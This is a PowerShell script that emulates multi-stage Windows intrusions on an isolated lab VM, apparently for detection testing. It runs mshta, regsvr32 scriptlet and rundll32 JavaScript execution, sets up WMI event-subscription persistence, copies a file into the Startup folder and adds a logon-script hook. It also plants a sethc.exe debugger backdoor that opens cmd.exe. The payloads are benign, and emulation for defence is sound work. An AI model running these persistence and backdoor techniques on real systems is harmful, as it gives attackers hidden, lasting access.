# Scripted multi-stage intrusion chains (not Atomic Red Team), run on the isolated lab VM.
# One chain per file, so that a Defender block of one chain does not stop the others. Each chain mimics an intrusion seen in public reports: stages run minutes apart, traces are left in place.
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$w = 'C:\Users\Public\Libraries\upd'; New-Item -ItemType Directory -Force $w | Out-Null
function Stage($n, [scriptblock]$b) { Write-Output "stage: $n"; try { & $b 2>&1 | Out-Null } catch { Write-Output "  error: $($_.Exception.Message)" }; Start-Sleep -Seconds (Get-Random -Min 20 -Max 50) }
function Enc($s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

  Stage 'mshta' { mshta.exe 'javascript:a=new ActiveXObject("WScript.Shell");a.Run("cmd /c echo mshta>C:\Users\Public\Libraries\upd\m.txt",0);close()' }
  Stage 'regsvr32 scrobj' { Set-Content "$w\a.sct" '<?XML version="1.0"?><scriptlet><registration progid="x" classid="{F0001111-0000-0000-0000-0000FEEDACDC}"><script language="JScript"><![CDATA[new ActiveXObject("WScr"+"ipt.Shell").Run("calc.exe")]]></script></registration></scriptlet>'; regsvr32 /s /n /u /i:"$w\a.sct" scrobj.dll }
  Stage 'rundll32 + installutil + msbuild style' { rundll32.exe 'javascript:"\..\mshtml,RunHTMLApplication ";document.write();new ActiveXObject("WScript.Shell").Run("cmd /c echo r>C:\Users\Public\Libraries\upd\r.txt")'; cscript //e:jscript "$w\none.js"; forfiles /p C:\Windows\System32 /m notepad.exe /c 'cmd /c echo forfiles' }
  Stage 'wmi event subscription' { $f=Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='upd';EventNamespace='root\cimv2';QueryLanguage='WQL';Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}; $c=Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='upd';CommandLineTemplate='cmd.exe /c echo wmi'}; Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c} }
  Stage 'startup, service dll, appinit style persistence' { Copy-Item "$env:SystemRoot\System32\calc.exe" "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\update.exe" -EA 0; reg add 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe' /v Debugger /t REG_SZ /d 'C:\Windows\System32\cmd.exe' /f; reg add 'HKCU\Environment' /v UserInitMprLogonScript /t REG_SZ /d "$w\run.ps1" /f }
Write-Output 'done'
